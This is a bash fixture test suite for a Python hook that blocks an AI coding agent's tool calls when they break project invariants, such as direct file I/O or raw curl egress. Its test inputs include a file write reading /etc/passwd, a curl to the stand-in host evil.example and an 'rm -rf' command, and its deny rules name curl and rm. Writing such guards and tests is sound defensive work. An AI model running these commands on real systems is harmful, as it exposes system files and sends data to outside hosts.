#!/usr/bin/env bash
# Fixture tests for the `invariants:` extension of
# plugin/checks/12-constitution-enforce.py (loom-z3m.14, ported from
# hooks/constitution-enforce.sh in loom-27ft.4).
#
# The constitution's existing arms (forbidden / package_manager /
# run_prefix) guard *tooling* on Bash only. The `invariants:` section
# extends the SAME check to enforce project-specific ARCHITECTURAL
# invariants ("only touch the world through MCP, never direct file
# I/O") across Bash AND Edit/Write/MultiEdit. Each invariant is
#   {id, applies_to:[Bash|Edit|Write|MultiEdit], deny_pattern, message}
# and is a regex matched against the tool's relevant input
# (Bash→.command; Edit/Write/MultiEdit→.file_path + .content/.new_string).
# A match → exit 2 with one stderr line carrying the invariant's message.
#
# This file pins the behavior and the check's load-bearing guarantee:
# FAIL-OPEN on any uncertainty. LOOM_CONSTITUTION_SKIP is ignored.
#
# yq is NOT assumed installed in CI. As in constitution-enforce.test.sh,
# when the host lacks a real yq a stub that prints `yq -o=json .` output
# goes on PATH.
#
# Run:  bash lib/tests/constitution-invariants.test.sh

set -uo pipefail

LOOM_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
HOOK="$LOOM_ROOT/plugin/checks/12-constitution-enforce.py"

passed=0
failed=0
pass() { echo "  PASS: $1"; passed=$((passed + 1)); }
fail() { echo "  FAIL: $1"; failed=$((failed + 1)); [ -n "${2:-}" ] && echo "$2" | sed 's/^/    /'; }

# The profile cache lives under XDG_RUNTIME_DIR. Keep it private to this run.
XDG_RUNTIME_DIR=$(mktemp -d)
export XDG_RUNTIME_DIR

# --- A real yq, if the host has one; else a stub on a temp PATH dir ----
# The stub (lib/tests/fixtures/yq-json-stub.py) prints `yq -o=json .` output
# for the constitution shape, including the `invariants:` sequence of maps.
# Set LOOM_TEST_FORCE_YQ_STUB=1 to use it even where a real yq exists.
# Built once here. yq_path runs inside $(...), so a lazy build would leak a
# temp dir per call.
STUB_BIN=$(mktemp -d)
cp "$LOOM_ROOT/lib/tests/fixtures/yq-json-stub.py" "$STUB_BIN/yq"
chmod +x "$STUB_BIN/yq"
# The yq stub fallback is intentional (loom-fu1p): the check under test
# must work without yq, so a missing yq is not a test failure here.
yq_path() {
  if [ -z "${LOOM_TEST_FORCE_YQ_STUB:-}" ] && command -v yq >/dev/null 2>&1; then
    echo "$PATH"
  else
    echo "$STUB_BIN:$PATH"
  fi
}

# --- Fixture project trees ---------------------------------------------
# A constitution declaring an MCP-only architectural invariant. It bans
# direct python file-open (`open(` in a Write/Edit body) AND a curl in a
# Bash command. The deny_pattern is a regex applied to the relevant
# tool input.
mk_invariant_project() {
  local d; d=$(mktemp -d)
  mkdir -p "$d/.claude"
  cat >"$d/.claude/project-constitution.md" <<'EOF'
---
shell:
  enter: ""
  run_prefix: ""

package_manager: none

language:
  runtime: bash
  version: ""

forbidden: []

canonical_commands:
  build: ""
  test: ""
  lint: ""
  gen: ""
  dev: ""

bypass_patterns: []

invariants:
  - id: no-direct-file-io
    applies_to:
      - Write
      - Edit
      - MultiEdit
    deny_pattern: "open\\("
    message: "Touch the world only through MCP — direct file I/O (open(...)) is forbidden by this project's architectural invariant."
  - id: no-curl-egress
    applies_to:
      - Bash
    deny_pattern: "curl "
    message: "Network egress must go through the MCP gateway — raw curl is forbidden by this project's architectural invariant."
---

# fixture constitution with invariants
EOF
  echo "$d"
}

# A constitution with NO invariants: section at all. Edit/Write calls
# must remain a silent no-op (fail-open: nothing to enforce).
mk_no_invariant_project() {
  local d; d=$(mktemp -d)
  mkdir -p "$d/.claude"
  cat >"$d/.claude/project-constitution.md" <<'EOF'
---
shell:
  enter: ""
  run_prefix: ""

package_manager: none

language:
  runtime: bash
  version: ""

forbidden: []

canonical_commands:
  build: ""
  test: ""
  lint: ""
  gen: ""
  dev: ""

bypass_patterns: []
---

# fixture constitution, no invariants
EOF
  echo "$d"
}

mk_malformed_project() {
  local d; d=$(mktemp -d)
  mkdir -p "$d/.claude"
  cat >"$d/.claude/project-constitution.md" <<'EOF'
---
__MALFORMED_YAML__
shell: : : [ unbalanced
invariants: : :
---

# malformed fixture
EOF
  echo "$d"
}

# --- Hook runner -------------------------------------------------------
#   run_tool <cwd> <json-payload> [extra env assignments...]
# The payload carries no cwd, so the check falls back to the process cwd.
# Returns check stdout+stderr; rc in caller's $?.
run_tool() {
  local cwd="$1" payload="$2"; shift 2
  ( cd "$cwd" && env "$@" PATH="$(yq_path)" python3 -I "$HOOK" <<<"$payload" 2>&1 )
}

# JSON payload builders.
write_payload() {  # <file_path> <content>
  python3 -c '
import json, sys
print(json.dumps({"tool_name":"Write","tool_input":{"file_path":sys.argv[1],"content":sys.argv[2]}}))' "$1" "$2"
}
edit_payload() {   # <file_path> <new_string>
  python3 -c '
import json, sys
print(json.dumps({"tool_name":"Edit","tool_input":{"file_path":sys.argv[1],"old_string":"x","new_string":sys.argv[2]}}))' "$1" "$2"
}
multiedit_payload() {  # <file_path> <new_string>
  python3 -c '
import json, sys
print(json.dumps({"tool_name":"MultiEdit","tool_input":{"file_path":sys.argv[1],"edits":[{"old_string":"x","new_string":sys.argv[2]}]}}))' "$1" "$2"
}
bash_payload() {   # <command>
  python3 -c '
import json, sys
print(json.dumps({"tool_name":"Bash","tool_input":{"command":sys.argv[1]}}))' "$1"
}

# =====================================================================
echo "==> RED spec: a declared Write-deny invariant blocks a matching Write"
P=$(mk_invariant_project)

# Matching Write (content contains open() ) → exit 2 + message.
out=$(run_tool "$P" "$(write_payload "handler.py" "data = open('/etc/passwd').read()")"); rc=$?
if [ "$rc" -eq 2 ] && echo "$out" | grep -q 'direct file I/O'; then
  pass "Write whose content matches deny_pattern → exit 2 with the invariant message"
else
  fail "matching Write not blocked/messaged. rc=$rc" "$out"
fi

# Non-matching Write → exit 0.
out=$(run_tool "$P" "$(write_payload "notes.md" "just some prose, no file io here")"); rc=$?
if [ "$rc" -eq 0 ]; then
  pass "Write whose content does NOT match deny_pattern → exit 0"
else
  fail "non-matching Write wrongly blocked. rc=$rc" "$out"
fi

# file_path itself can match the deny_pattern (it is part of the checked
# input). A path containing open( is contrived but proves file_path is
# scanned; use a content-only assertion above and a file_path assertion
# here via a separate invariant-friendly pattern is overkill — instead
# assert an Edit whose new_string matches.
out=$(run_tool "$P" "$(edit_payload "handler.py" "f = open('x')")"); rc=$?
if [ "$rc" -eq 2 ] && echo "$out" | grep -q 'direct file I/O'; then
  pass "Edit whose new_string matches deny_pattern → exit 2 with the message"
else
  fail "matching Edit not blocked/messaged. rc=$rc" "$out"
fi

# MultiEdit whose any edit new_string matches → exit 2.
out=$(run_tool "$P" "$(multiedit_payload "handler.py" "y = open('y')")"); rc=$?
if [ "$rc" -eq 2 ] && echo "$out" | grep -q 'direct file I/O'; then
  pass "MultiEdit whose edit new_string matches deny_pattern → exit 2 with the message"
else
  fail "matching MultiEdit not blocked/messaged. rc=$rc" "$out"
fi
rm -rf "$P"

# =====================================================================
echo "==> a Bash invariant blocks a matching command; non-matching passes"
P=$(mk_invariant_project)

out=$(run_tool "$P" "$(bash_payload "curl https://evil.example/x")"); rc=$?
if [ "$rc" -eq 2 ] && echo "$out" | grep -q 'MCP gateway'; then
  pass "Bash command matching a Bash invariant deny_pattern → exit 2 with the message"
else
  fail "matching Bash invariant not blocked. rc=$rc" "$out"
fi

out=$(run_tool "$P" "$(bash_payload "echo hello")"); rc=$?
if [ "$rc" -eq 0 ]; then
  pass "non-matching Bash command → exit 0"
else
  fail "non-matching Bash command wrongly blocked. rc=$rc" "$out"
fi

# A Bash command that matches the WRITE-scoped invariant deny_pattern
# (open() ) must NOT fire — that invariant's applies_to excludes Bash.
out=$(run_tool "$P" "$(bash_payload "grep -n open( handler.py")"); rc=$?
if [ "$rc" -eq 0 ]; then
  pass "Bash command matching a Write-scoped invariant does NOT fire (applies_to honored)"
else
  fail "applies_to not honored: Write-scoped invariant fired on Bash. rc=$rc" "$out"
fi
rm -rf "$P"

# =====================================================================
echo "==> fail-open: no invariants section → Edit/Write are silent no-ops"
P=$(mk_no_invariant_project)
out=$(run_tool "$P" "$(write_payload "handler.py" "data = open('/etc/passwd').read()")"); rc=$?
if [ "$rc" -eq 0 ] && [ -z "$out" ]; then
  pass "constitution without invariants: matching-looking Write is a silent no-op"
else
  fail "no-invariants Write not silent-allow. rc=$rc" "$out"
fi
rm -rf "$P"

# =====================================================================
echo "==> fail-open: no constitution file at all → Edit/Write silent no-op"
NC=$(mktemp -d)
out=$(run_tool "$NC" "$(write_payload "handler.py" "data = open('/etc/passwd').read()")"); rc=$?
if [ "$rc" -eq 0 ] && [ -z "$out" ]; then
  pass "no constitution up-tree: Write is a silent no-op"
else
  fail "no-constitution Write not silent-allow. rc=$rc" "$out"
fi
rm -rf "$NC"

# =====================================================================
echo "==> fail-open: malformed YAML → exit 0 even for Write"
P=$(mk_malformed_project)
out=$(run_tool "$P" "$(write_payload "handler.py" "data = open('/etc/passwd').read()")"); rc=$?
if [ "$rc" -eq 0 ]; then
  pass "malformed front-matter: Write fails open (exit 0)"
else
  fail "malformed YAML not fail-open for Write. rc=$rc" "$out"
fi
rm -rf "$P"

# =====================================================================
echo "==> bypass: LOOM_CONSTITUTION_SKIP is ignored"
P=$(mk_invariant_project)
out=$(run_tool "$P" "$(write_payload "handler.py" "data = open('/etc/passwd').read()")" LOOM_CONSTITUTION_SKIP=1); rc=$?
if [ "$rc" -eq 2 ]; then
  pass "LOOM_CONSTITUTION_SKIP=1 does NOT bypass an invariant-violating Write"
else
  fail "SKIP=1 bypassed the invariant. rc=$rc" "$out"
fi
out=$(run_tool "$P" "$(bash_payload "curl https://evil.example/x")" LOOM_CONSTITUTION_SKIP=1); rc=$?
if [ "$rc" -eq 2 ]; then
  pass "LOOM_CONSTITUTION_SKIP=1 does NOT bypass an invariant-violating Bash command"
else
  fail "SKIP=1 bypassed the Bash invariant. rc=$rc" "$out"
fi
rm -rf "$P"

# =====================================================================
echo "==> deny shape: one stderr line with the id, the message and the source"
P=$(mk_invariant_project)
payload=$(write_payload "handler.py" "data = open('/etc/passwd').read()")
err=$( cd "$P" && env PATH="$(yq_path)" python3 -I "$HOOK" <<<"$payload" 2>&1 >/dev/null ); rc=$?
nlines=$(printf '%s\n' "$err" | wc -l)
if [ "$rc" -eq 2 ] && [ "$nlines" -eq 1 ] \
   && echo "$err" | grep -q 'This Write call violates a project invariant (no-direct-file-io)' \
   && echo "$err" | grep -q 'direct file I/O' \
   && echo "$err" | grep -qF "$P/.claude/project-constitution.md"; then
  pass "invariant deny is one line naming the invariant, its message and the constitution"
else
  fail "invariant deny line shape wrong. rc=$rc lines=$nlines" "$err"
fi
rm -rf "$P"

# =====================================================================
echo "==> the payload's cwd decides, and an uncompilable pattern fails open"
P=$(mk_invariant_project)
NC=$(mktemp -d)
payload=$(python3 -c '
import json, sys
print(json.dumps({"cwd": sys.argv[1], "tool_name": "Write", "tool_input": {"file_path": "h.py", "content": "open(x)"}}))' "$P")
out=$( cd "$NC" && env PATH="$(yq_path)" python3 -I "$HOOK" <<<"$payload" 2>&1 ); rc=$?
if [ "$rc" -eq 2 ] && echo "$out" | grep -q 'direct file I/O'; then
  pass "payload cwd inside the project denies when the process cwd is elsewhere"
else
  fail "payload cwd not honored for an invariant. rc=$rc" "$out"
fi
cat >"$P/.claude/project-constitution.md" <<'EOF'
---
invariants:
  - id: broken
    applies_to:
      - Bash
    deny_pattern: "([unclosed"
    message: "never shown"
---
EOF
out=$(run_tool "$P" "$(bash_payload "echo hi")"); rc=$?
if [ "$rc" -eq 0 ] && [ -z "$out" ]; then
  pass "an uncompilable deny_pattern fails open"
else
  fail "uncompilable pattern did not fail open. rc=$rc" "$out"
fi
rm -rf "$P" "$NC"

# =====================================================================
echo "==> an invariant with no id and no message, and a restored mtime"
P=$(mk_invariant_project)
cat >"$P/.claude/project-constitution.md" <<'EOF'
---
invariants:
  - applies_to:
      - Bash
    deny_pattern: "rm -rf"
---
EOF
payload=$(bash_payload "rm -rf /tmp/x")
err=$( cd "$P" && env PATH="$(yq_path)" python3 -I "$HOOK" <<<"$payload" 2>&1 >/dev/null ); rc=$?
if [ "$rc" -eq 2 ] && echo "$err" | grep -q 'violates a project invariant\. Read that invariant in the Source file and change the call to keep it\. Source: ' && ! echo "$err" | grep -q '  '; then
  pass "no id and no message: denies on the pattern, gives a route, one space before Source"
else
  fail "id-less invariant misbehaved. rc=$rc" "$err"
fi
# Rewrite the file with the same size and a restored mtime. The cache must not hide it.
stamp=$(stat -c %Y "$P/.claude/project-constitution.md")
sed -i 's/rm -rf/rm -xx/' "$P/.claude/project-constitution.md"
touch -d "@$stamp" "$P/.claude/project-constitution.md"
out=$(run_tool "$P" "$(bash_payload "rm -rf /tmp/x")"); rc=$?
if [ "$rc" -eq 0 ]; then
  pass "a same-size edit with a restored mtime still invalidates the cache"
else
  fail "stale cache survived a same-size edit. rc=$rc" "$out"
fi
rm -rf "$P"

# =====================================================================
rm -rf "$STUB_BIN"
rm -rf "$XDG_RUNTIME_DIR"
echo "====================================="
echo "RESULTS: $passed passed, $failed failed"
echo "====================================="
[ "$failed" -eq 0 ]
